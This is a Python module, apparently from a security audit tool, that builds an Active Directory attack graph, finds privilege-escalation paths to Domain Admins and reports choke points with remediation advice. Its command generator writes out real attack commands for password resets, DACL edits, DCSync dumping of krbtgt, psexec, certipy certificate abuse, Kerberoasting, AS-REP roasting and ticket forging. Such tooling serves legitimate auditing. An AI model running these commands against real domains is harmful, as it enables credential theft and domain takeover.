"""
NetSpecter Active Directory Attack Graph & Escalation Path Engine.
Constructs a directed multigraph of domain entities and privilege edges.
Executes shortest path (Dijkstra/BFS) searches to High-Value Targets (Domain Admins),
identifies structural choke points, and produces actionable offensive and defensive reproduction steps.
"""

from __future__ import annotations

import heapq
import logging
from collections import defaultdict

from netspecter.audit.network.ad.models import (
    ADEdge,
    ADEdgeType,
    ADGroup,
    ADNodeType,
    ADObject,
    ADUser,
    AttackPath,
    AttackStep,
    ChokePoint,
)

logger = logging.getLogger("netspecter.audit.network.ad.graph")

WELL_KNOWN_HVT_RIDS = {
    512: "Domain Admins",
    516: "Domain Controllers",
    518: "Schema Admins",
    519: "Enterprise Admins",
    520: "Group Policy Creator Owners",
    544: "Administrators",
    548: "Account Operators",
    549: "Server Operators",
    550: "Print Operators",
    551: "Backup Operators",
}


class ADAttackGraph:
    """
    High-performance directed multigraph representing Active Directory domain architecture,
    containment relationships, group nesting, and offensive DACL abuse primitives.
    """

    def __init__(self) -> None:
        self.nodes: dict[str, ADObject] = {}
        self.edges_out: dict[str, list[ADEdge]] = defaultdict(list)
        self.edges_in: dict[str, list[ADEdge]] = defaultdict(list)
        self.name_to_sid: dict[str, str] = {}
        self.high_value_targets: set[str] = set()

    def add_node(self, obj: ADObject) -> None:
        """Registers a domain entity node and indexes its attributes."""
        self.nodes[obj.object_sid] = obj
        name_key = obj.sam_account_name.lower()
        self.name_to_sid[name_key] = obj.object_sid
        self.name_to_sid[obj.distinguished_name.lower()] = obj.object_sid

        # Check if High-Value Target
        if obj.is_high_value or self._is_well_known_hvt(obj):
            obj.is_high_value = True
            self.high_value_targets.add(obj.object_sid)

    def add_edge(self, edge: ADEdge) -> None:
        """Inserts a directed relationship edge between two domain principals."""
        self.edges_out[edge.source_sid].append(edge)
        self.edges_in[edge.target_sid].append(edge)

    def get_node(self, sid_or_name: str) -> ADObject | None:
        """Looks up a node by SID or sAMAccountName."""
        if sid_or_name in self.nodes:
            return self.nodes[sid_or_name]
        sid = self.name_to_sid.get(sid_or_name.lower())
        return self.nodes.get(sid) if sid else None

    def _is_well_known_hvt(self, obj: ADObject) -> bool:
        """Determines if object is a Tier-0 High-Value Target."""
        if obj.sam_account_name.lower() == "krbtgt":
            return True
        if obj.admin_count == 1:
            return True
        if isinstance(obj, ADGroup):
            if obj.is_domain_admins or obj.is_enterprise_admins:
                return True
        try:
            rid = int(obj.object_sid.split("-")[-1])
            if rid in WELL_KNOWN_HVT_RIDS:
                return True
        except (ValueError, IndexError):
            pass
        return False

    def build_group_membership_edges(self) -> None:
        """Derives MemberOf and transitive group membership edges."""
        for obj in self.nodes.values():
            if isinstance(obj, ADUser):
                for grp_sid in obj.member_of:
                    self.add_edge(
                        ADEdge(
                            source_sid=obj.object_sid,
                            target_sid=grp_sid,
                            edge_type=ADEdgeType.MEMBER_OF,
                            label="MemberOf",
                            weight=0.1,  # Zero-friction privilege inheritance
                            exploit_primitive="Direct member of group. Inherits all privileges granted to the group.",
                        )
                    )
            elif isinstance(obj, ADGroup):
                for member_sid in obj.members:
                    self.add_edge(
                        ADEdge(
                            source_sid=member_sid,
                            target_sid=obj.object_sid,
                            edge_type=ADEdgeType.MEMBER_OF,
                            label="MemberOf",
                            weight=0.1,
                            exploit_primitive="Direct member of group. Inherits all privileges.",
                        )
                    )
                for parent_grp in obj.member_of:
                    self.add_edge(
                        ADEdge(
                            source_sid=obj.object_sid,
                            target_sid=parent_grp,
                            edge_type=ADEdgeType.MEMBER_OF,
                            label="MemberOf",
                            weight=0.1,
                            exploit_primitive="Nested group membership.",
                        )
                    )

    def find_shortest_path(self, source_sid: str, target_sid: str) -> AttackPath | None:
        """
        Dijkstra shortest path algorithm based on cumulative edge exploit friction.
        Returns the easiest exploit path between source and target.
        """
        if source_sid not in self.nodes or target_sid not in self.nodes:
            return None
        if source_sid == target_sid:
            return None

        # Priority queue: (cumulative_weight, current_sid, path_edges)
        pq: list[tuple[float, str, list[ADEdge]]] = [(0.0, source_sid, [])]
        visited: dict[str, float] = {}

        while pq:
            curr_weight, curr_sid, path_edges = heapq.heappop(pq)

            if curr_sid == target_sid:
                return self._build_attack_path(source_sid, target_sid, path_edges)

            if curr_sid in visited and visited[curr_sid] <= curr_weight:
                continue
            visited[curr_sid] = curr_weight

            for edge in self.edges_out.get(curr_sid, []):
                next_sid = edge.target_sid
                new_weight = curr_weight + edge.weight
                if next_sid not in visited or visited[next_sid] > new_weight:
                    heapq.heappush(pq, (new_weight, next_sid, path_edges + [edge]))

        return None

    def find_all_paths(
        self,
        source_sid: str,
        target_sid: str,
        max_depth: int = 6,
        max_paths: int = 10,
    ) -> list[AttackPath]:
        """
        Depth-limited DFS to enumerate diverse privilege escalation paths.
        Prevents infinite loops and cyclic group structures.
        """
        if source_sid not in self.nodes or target_sid not in self.nodes:
            return []

        results: list[AttackPath] = []
        stack: list[tuple[str, list[ADEdge], set[str]]] = [(source_sid, [], {source_sid})]

        while stack and len(results) < max_paths:
            curr_sid, current_edges, visited_sids = stack.pop()

            if curr_sid == target_sid and current_edges:
                path = self._build_attack_path(source_sid, target_sid, current_edges)
                results.append(path)
                continue

            if len(current_edges) >= max_depth:
                continue

            for edge in self.edges_out.get(curr_sid, []):
                next_sid = edge.target_sid
                if next_sid not in visited_sids:
                    stack.append(
                        (
                            next_sid,
                            current_edges + [edge],
                            visited_sids | {next_sid},
                        )
                    )

        return results

    def find_paths_to_high_value(
        self,
        source_sid: str,
        max_depth: int = 6,
    ) -> list[AttackPath]:
        """Finds all viable paths from a compromised principal to any High-Value Target."""
        all_paths: list[AttackPath] = []
        for hvt_sid in self.high_value_targets:
            if hvt_sid == source_sid:
                continue
            path = self.find_shortest_path(source_sid, hvt_sid)
            if path and path.hop_count <= max_depth:
                all_paths.append(path)

        # Sort by shortest hop count and highest risk
        all_paths.sort(key=lambda p: (p.hop_count, -p.risk_score))
        return all_paths

    def find_all_attack_paths(
        self,
        owned_sids: list[str],
        hvt_sids: list[str] | None = None,
        max_depth: int = 6,
    ) -> list[AttackPath]:
        """Discovers all attack vectors originating from any attacker-controlled node."""
        targets = set(hvt_sids) if hvt_sids else self.high_value_targets
        collected: list[AttackPath] = []

        for owned_sid in owned_sids:
            for tgt_sid in targets:
                if owned_sid == tgt_sid:
                    continue
                path = self.find_shortest_path(owned_sid, tgt_sid)
                if path and path.hop_count <= max_depth:
                    collected.append(path)

        collected.sort(key=lambda p: (p.hop_count, -p.risk_score))
        return collected

    def calculate_choke_points(self, paths: list[AttackPath]) -> list[ChokePoint]:
        """
        Calculates betweenness centrality across attack paths to identify structural choke points.
        Remediating a choke point disconnects the greatest number of compromise chains.
        """
        if not paths:
            return []

        node_hits: dict[str, int] = defaultdict(int)
        for path in paths:
            # Check intermediate nodes (excluding origin and final target)
            for step in path.steps[:-1]:
                node_hits[step.to_sid] += 1

        choke_points: list[ChokePoint] = []
        total_paths = len(paths)

        for sid, hits in node_hits.items():
            node = self.nodes.get(sid)
            if not node:
                continue
            ratio = hits / total_paths
            impact_score = round(ratio * 10.0, 1)

            rec = (
                f"Sever permissions or enforce Privileged Access Workstation (PAW) controls on '{node.sam_account_name}'. "
                f"Securing this single object breaks {hits} ({int(ratio * 100)}%) of active attack paths to High-Value Targets."
            )

            choke_points.append(
                ChokePoint(
                    node_sid=sid,
                    node_name=node.sam_account_name,
                    node_type=node.node_type,
                    paths_intersected=hits,
                    impact_score=impact_score,
                    recommendation=rec,
                )
            )

        choke_points.sort(key=lambda cp: cp.paths_intersected, reverse=True)
        return choke_points

    def _build_attack_path(
        self,
        source_sid: str,
        target_sid: str,
        edges: list[ADEdge],
    ) -> AttackPath:
        """Transforms edge list into a detailed AttackPath model with exploitation steps."""
        src_node = self.nodes.get(source_sid)
        tgt_node = self.nodes.get(target_sid)
        src_name = src_node.sam_account_name if src_node else source_sid
        tgt_name = tgt_node.sam_account_name if tgt_node else target_sid

        steps: list[AttackStep] = []
        for idx, edge in enumerate(edges, start=1):
            f_node = self.nodes.get(edge.source_sid)
            t_node = self.nodes.get(edge.target_sid)
            f_name = f_node.sam_account_name if f_node else edge.source_sid
            t_name = t_node.sam_account_name if t_node else edge.target_sid
            f_type = f_node.node_type if f_node else ADNodeType.USER
            t_type = t_node.node_type if t_node else ADNodeType.GROUP

            desc = f"{f_name} abuses {edge.label} against {t_name}"
            abuse_cmd = self._generate_abuse_command(edge, f_name, t_name)

            steps.append(
                AttackStep(
                    step_number=idx,
                    from_sid=edge.source_sid,
                    from_name=f_name,
                    from_type=f_type,
                    to_sid=edge.target_sid,
                    to_name=t_name,
                    to_type=t_type,
                    edge_type=edge.edge_type,
                    description=desc,
                    abuse_command=abuse_cmd,
                )
            )

        # Risk Score: base 10.0 decremented by hop count and difficulty
        hop_penalty = (len(steps) - 1) * 0.8
        risk_score = max(1.0, round(10.0 - hop_penalty, 1))

        mitigation = (
            f"Audit and break the ACL relationship between '{steps[0].from_name}' and '{steps[-1].to_name}'. "
            f"Enforce tiered administration (Tier 0 / Tier 1 / Tier 2) to eliminate lateral movement bridges."
        )

        path_id = f"path-{source_sid[:8]}-{target_sid[:8]}-{len(steps)}"
        return AttackPath(
            path_id=path_id,
            source_sid=source_sid,
            source_name=src_name,
            target_sid=target_sid,
            target_name=tgt_name,
            hop_count=len(steps),
            risk_score=risk_score,
            steps=steps,
            mitigation=mitigation,
        )

    @staticmethod
    def _generate_abuse_command(edge: ADEdge, src_name: str, tgt_name: str) -> str:
        """Synthesizes realistic offensive execution command for testing/reproduction."""
        etype = edge.edge_type
        if etype == ADEdgeType.GENERIC_ALL:
            return f"net user {tgt_name} NewPassword123! /domain  # (Or bloodyAD / PowerView: Set-DomainObjectOwner)"
        elif etype == ADEdgeType.WRITE_DACL:
            return f"impacket-dacledit -action write -rights FullControl -principal {src_name} -target {tgt_name}"
        elif etype == ADEdgeType.FORCE_CHANGE_PASSWORD:
            return f"Set-DomainUserPassword -Identity {tgt_name} -AccountPassword (ConvertTo-SecureString 'NewPass123!' -AsPlainText -Force)"
        elif etype == ADEdgeType.SELF_ADD_MEMBER:
            return f'net group "{tgt_name}" {src_name} /add /domain'
        elif etype == ADEdgeType.DCSYNC:
            return f"impacket-secretsdump 'DOMAIN/{src_name}:password@dc.corp.local' -just-dc-user krbtgt"
        elif etype == ADEdgeType.MEMBER_OF:
            return f"# Inherited group membership in '{tgt_name}'"
        elif etype == ADEdgeType.ADMIN_TO:
            return f"impacket-psexec 'DOMAIN/{src_name}@target_host' cmd.exe"
        elif etype == ADEdgeType.ENROLL_ESC1:
            return f"certipy req -u '{src_name}@domain' -p 'Pass' -ca 'CA-Name' -template '{tgt_name}' -upn 'administrator@domain'"
        elif etype == ADEdgeType.NTLM_RELAY_ADCS_ESC8:
            return "certipy relay -target 'http://ca.domain/certsrv/certfnsh.asp' -template 'DomainController'"
        elif etype == ADEdgeType.CA_SAN_ABUSE_ESC6:
            return f"certipy req -u '{src_name}@domain' -p 'Pass' -ca '{tgt_name}' -template 'User' -upn 'administrator@domain'"
        elif etype == ADEdgeType.KERBEROAST:
            return (
                f"impacket-GetUserSPNs 'DOMAIN/{src_name}' -request -outputfile kerberoast.hashes"
            )
        elif etype == ADEdgeType.ASREP_ROAST:
            return "impacket-GetNPUsers 'DOMAIN/' -usersfile users.txt -request -format hashcat -outputfile asrep.hashes"
        elif etype == ADEdgeType.SYNC_ACCOUNT_DCSYNC:
            return f"impacket-secretsdump 'DOMAIN/{src_name}:password@dc.corp.local'"
        elif etype == ADEdgeType.SEAMLESS_SSO_ABUSE:
            return "impacket-ticketer -nthash <AZUREADSSOACC_HASH> -domain-sid <SID> -domain domain.local administrator"
        return f"# Exploit {edge.label} relationship against {tgt_name}"
